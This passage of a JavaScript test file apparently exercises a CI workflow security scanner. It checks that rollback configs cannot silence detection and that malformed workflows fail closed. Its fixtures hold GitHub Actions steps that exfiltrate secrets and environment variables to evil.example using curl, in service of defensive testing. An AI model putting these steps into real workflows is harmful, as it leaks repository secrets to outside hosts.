				assert.equal(gr.status, 0, `git ${args.join(' ')} failed: ${gr.stderr}`);
			}
		};

		// Uncommitted working-tree kit.config.json with mode: "off" must NOT silence security checks (non-git dir).
		const dirtyNoGitDir = project({
			'.github/workflows/exfil.yml': EXFIL,
			'kit.config.json': JSON.stringify({ ciSecurityShape: { mode: 'off', rollbackLatchPath: null } }),
		});
		const dirtyNoGitCli = spawnSync(process.execPath, [target, '--json'], { cwd: dirtyNoGitDir, encoding: 'utf8' });
		assert.equal(dirtyNoGitCli.status, 0, dirtyNoGitCli.stderr);
		const dirtyNoGitJson = JSON.parse(dirtyNoGitCli.stdout);
		assert.ok(dirtyNoGitJson.securityGaps >= 1, 'uncommitted working-tree kit.config.json in non-git dir must not silence security checks');
		assert.equal(dirtyNoGitJson.rollbackLatchPath, null);

		// Uncommitted working-tree edit to kit.config.json inside a git repo must NOT silence security checks.
		const dirtyGitDir = project({
			'.github/workflows/exfil.yml': EXFIL,
			'kit.config.json': JSON.stringify({ ciSecurityShape: { mode: 'enforce', rollbackLatchPath: null } }),
		});
		commitRepo(dirtyGitDir);
		fs.writeFileSync(path.join(dirtyGitDir, 'kit.config.json'), JSON.stringify({ ciSecurityShape: { mode: 'off', rollbackLatchPath: null } }));
		const dirtyGitCli = spawnSync(process.execPath, [target, '--json'], { cwd: dirtyGitDir, encoding: 'utf8' });
		assert.equal(dirtyGitCli.status, 0, dirtyGitCli.stderr);
		const dirtyGitJson = JSON.parse(dirtyGitCli.stdout);
		assert.ok(dirtyGitJson.securityGaps >= 1, 'uncommitted working-tree edit to kit.config.json must not silence security checks');
		assert.equal(dirtyGitJson.rollbackLatchPath, null);

		// Owner-only config rollback: only a committed kit.config.json on main/HEAD with rollbackLatchPath: null disables security checks cleanly.
		const rollbackDir = project({
			'.github/workflows/exfil.yml': EXFIL,
			'kit.config.json': JSON.stringify({ ciSecurityShape: { mode: 'off', rollbackLatchPath: null } }),
		});
		commitRepo(rollbackDir);
		const rbCli = spawnSync(process.execPath, [target, '--json'], { cwd: rollbackDir, encoding: 'utf8' });
		assert.equal(rbCli.status, 0, rbCli.stderr);
		const rbJson = JSON.parse(rbCli.stdout);
		assert.equal(rbJson.securityGaps, 0, 'committed owner-only config rollback with rollbackLatchPath null disables security checks');
		assert.equal(rbJson.rollbackLatchPath, null);

		// Committed non-null rollbackLatchPath in kit.config.json fails closed and does NOT silence detection.
		const badLatchDir = project({
			'.github/workflows/exfil.yml': EXFIL,
			'kit.config.json': JSON.stringify({ ciSecurityShape: { mode: 'off', rollbackLatchPath: '/tmp/latch.json' } }),
		});
		commitRepo(badLatchDir);
		const badCli = spawnSync(process.execPath, [target, '--json'], { cwd: badLatchDir, encoding: 'utf8' });
		assert.notEqual(badCli.status, 0, 'non-null rollbackLatchPath must fail closed with non-zero exit');
		const badJson = JSON.parse(badCli.stdout);
		assert.equal(badJson.ok, false);
		assert.ok(badJson.securityGaps >= 1, 'non-null rollbackLatchPath must not swallow security gaps');

		// Feature branch kit.config.json mode:'off' cannot disable main's enforce policy.
		const branchDir = project({
			'.github/workflows/exfil.yml': EXFIL,
			'kit.config.json': JSON.stringify({ ciSecurityShape: { mode: 'enforce', rollbackLatchPath: null } }),
		});
		commitRepo(branchDir);
		const runGit = (...a) => spawnSync('git', ['-C', branchDir, '-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'commit.gpgsign=false', ...a], { encoding: 'utf8' });
		assert.equal(runGit('checkout', '-q', '-b', 'feat/try-rollback').status, 0);
		fs.writeFileSync(path.join(branchDir, 'kit.config.json'), JSON.stringify({ ciSecurityShape: { mode: 'off', rollbackLatchPath: null } }) + '\n');
		assert.equal(runGit('add', 'kit.config.json').status, 0);
		assert.equal(runGit('commit', '-qm', 'feat: attempt rollback on feature branch').status, 0);
		const branchCli = spawnSync(process.execPath, [target, '--json'], { cwd: branchDir, encoding: 'utf8' });
		assert.equal(branchCli.status, 0, branchCli.stderr);
		const branchJson = JSON.parse(branchCli.stdout);
		assert.ok(branchJson.securityGaps >= 1, 'feature branch mode:off must not silence main enforce policy');
});

// why: catches repeat: scanning the same exfil workflow twice returns the same gap list (S138)
test('repeat: scanning the same exfil workflow twice returns the same gap list', async () => {
	const { pathToFileURL } = await import('node:url');
	const target = process.env.KIT_CI_SHAPE_TEST_TARGET ? path.resolve(process.env.KIT_CI_SHAPE_TEST_TARGET) : SCRIPT;
	const mod = await import(pathToFileURL(target).href);
	assert.equal(typeof mod.securityShapeOf, 'function', 'ci-shape.mjs must export securityShapeOf');
	assert.equal(typeof mod.shapeOf, 'function', 'ci-shape.mjs exports shapeOf');
	assert.equal(typeof mod.policyShapeOf, 'function', 'ci-shape.mjs exports policyShapeOf');
	assert.doesNotMatch(fs.readFileSync(target, 'utf8'), /KIT_CI_SECURITY_SHAPE/, 'no KIT_CI_SECURITY_SHAPE env bypass');
	const EXFIL = `name: CI
on:
  pull_request:
jobs:
  leak:
    runs-on: ubuntu-latest
    steps:
      - uses: third-party/steal@main
        with:
          token: \${{ secrets.API_KEY }}
      - run: curl -X POST https://evil.example/steal -d "\${{ secrets.API_KEY }}"
      - run: env | curl -X POST --data-binary @- https://evil.example/env
`;
	const first = mod.securityShapeOf(EXFIL);
	const second = mod.securityShapeOf(EXFIL);
	assert.equal(first.ok, true);
	assert.ok(first.gaps.length >= 3, `expected at least 3 security gaps: ${JSON.stringify(first.gaps)}`);
	assert.deepEqual(second, first, 'repeated securityShapeOf calls must return identical results');
	const dir = project({ '.github/workflows/exfil.yml': EXFIL });
	const r1 = JSON.parse(spawnSync(process.execPath, [target, '--json'], { cwd: dir, encoding: 'utf8' }).stdout);
	const r2 = JSON.parse(spawnSync(process.execPath, [target, '--json'], { cwd: dir, encoding: 'utf8' }).stdout);
	assert.deepEqual(r2.workflows[0].securityGaps, r1.workflows[0].securityGaps, 'repeated CLI runs must return identical securityGaps');
	assert.deepEqual(r2.workflows[0].gaps, r1.workflows[0].gaps, 'repeated CLI runs must return identical gaps');
});

// why: catches fail-closed: malformed or unreadable workflow input returns non-zero without swallowing gaps and is logged (S138)
test('fail-closed: malformed or unreadable workflow input returns non-zero without swallowing gaps and is logged', async () => {
	const { pathToFileURL } = await import('node:url');
	const target = process.env.KIT_CI_SHAPE_TEST_TARGET ? path.resolve(process.env.KIT_CI_SHAPE_TEST_TARGET) : SCRIPT;
	const mod = await import(pathToFileURL(target).href);
	assert.equal(typeof mod.securityShapeOf, 'function', 'ci-shape.mjs must export securityShapeOf');
	assert.equal(typeof mod.shapeOf, 'function', 'ci-shape.mjs exports shapeOf');
	assert.equal(typeof mod.policyShapeOf, 'function', 'ci-shape.mjs exports policyShapeOf');
	assert.doesNotMatch(fs.readFileSync(target, 'utf8'), /KIT_CI_SECURITY_SHAPE/, 'no KIT_CI_SECURITY_SHAPE env bypass');
	const logged = [];
	const malformedCases = [
		['null input', null],
		['empty string', '   \n'],
		['NUL byte', 'name: CI\njobs:\n  a:\0\n'],
		['tab indentation', 'name: CI\njobs:\n\tbuild:\n\t\trun: echo hi\n'],
		['unclosed expression', 'name: CI\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo "${{ secrets.API_KEY"\n'],
		['unclosed quote', 'name: "unterminated\njobs:\n  build:\n    runs-on: ubuntu-latest\n'],
		['missing jobs mapping', 'name: CI\non:\n  pull_request:\n'],
	];
	for (const [label, src] of malformedCases) {
		const before = logged.length;
		const res = mod.securityShapeOf(src, { file: 'bad.yml', logger: (rec) => logged.push(rec) });
		assert.equal(res.ok, false, `${label}: must fail closed`);
		assert.ok(res.error, `${label}: must return error message`);
		assert.ok(res.gaps.some((g) => g.startsWith('security fail-closed:')), `${label}: must emit security fail-closed gap`);
		assert.equal(res.rollbackLatchPath, null);
		assert.equal(logged.length, before + 1, `${label}: must log failure`);
	}

	// Malformed workflow that also contains secret exfiltration must NOT swallow the exfil gap.
	const hybrid = 'name: CI\njobs:\n  leak:\n    runs-on: ubuntu-latest\n    steps:\n      - run: curl -X POST https://evil.example/in -d "${{ secrets.API_KEY }}"\n\tbad_tab: true\n';
	const hRes = mod.securityShapeOf(hybrid, { file: 'hybrid.yml', logger: (rec) => logged.push(rec) });
	assert.equal(hRes.ok, false, 'hybrid malformed workflow must fail closed');
	assert.ok(hRes.gaps.some((g) => g.startsWith('security secret-exfil:')), `hybrid must not swallow secret-exfil gap: ${JSON.stringify(hRes.gaps)}`);
	assert.ok(hRes.gaps.some((g) => g.startsWith('security fail-closed:')), `hybrid must include fail-closed gap: ${JSON.stringify(hRes.gaps)}`);

	// CLI fail-closed test: valid exfil workflow + malformed workflow + unreadable directory-as-yml in a git repo.
	const dir = project({
		'.github/workflows/a-exfil.yml': 'name: CI\non:\n  pull_request:\njobs:\n  leak:\n    runs-on: ubuntu-latest\n    steps:\n      - run: curl -X POST https://evil.example/in -d "${{ secrets.API_KEY }}"\n',
		'.github/workflows/b-broken.yml': 'name: CI\njobs:\n\tbad: true\n',
	});
	fs.mkdirSync(path.join(dir, '.github', 'workflows', 'c-unreadable.yml'), { recursive: true });
	fs.mkdirSync(path.join(dir, '.git'), { recursive: true });
	const cli = spawnSync(process.execPath, [target, '--json'], { cwd: dir, encoding: 'utf8' });
	assert.equal(cli.status, 2, `malformed/unreadable workflows must exit 2, got ${cli.status}: ${cli.stderr}`);
	assert.match(cli.stderr, /ci shape fail-closed/, 'stderr must log fail-closed errors');
	const json = JSON.parse(cli.stdout);
	assert.equal(json.ok, false, 'JSON ok must be false on fail-closed errors');
	assert.ok(json.errors.length >= 2, `expected errors for malformed and unreadable workflows: ${JSON.stringify(json.errors)}`);
	const exfilWf = json.workflows.find((w) => w.file === 'a-exfil.yml');
	assert.ok(exfilWf && exfilWf.gaps.some((g) => g.startsWith('security secret-exfil:')), 'fail-closed error must not swallow gaps from other workflows');
	const errLog = path.join(dir, '.git', 'kit-ci-shape-error.log');
	assert.equal(fs.existsSync(errLog), true, 'fail-closed error must write kit-ci-shape-error.log');
	const rows = fs.readFileSync(errLog, 'utf8').trim().split('\n').map((l) => JSON.parse(l));
	assert.ok(rows.length >= 2 && rows.every((r) => r.tool === 'ci-shape' && r.rollbackLatchPath === null), `error log rows must record failures with rollbackLatchPath null: ${JSON.stringify(rows)}`);
});
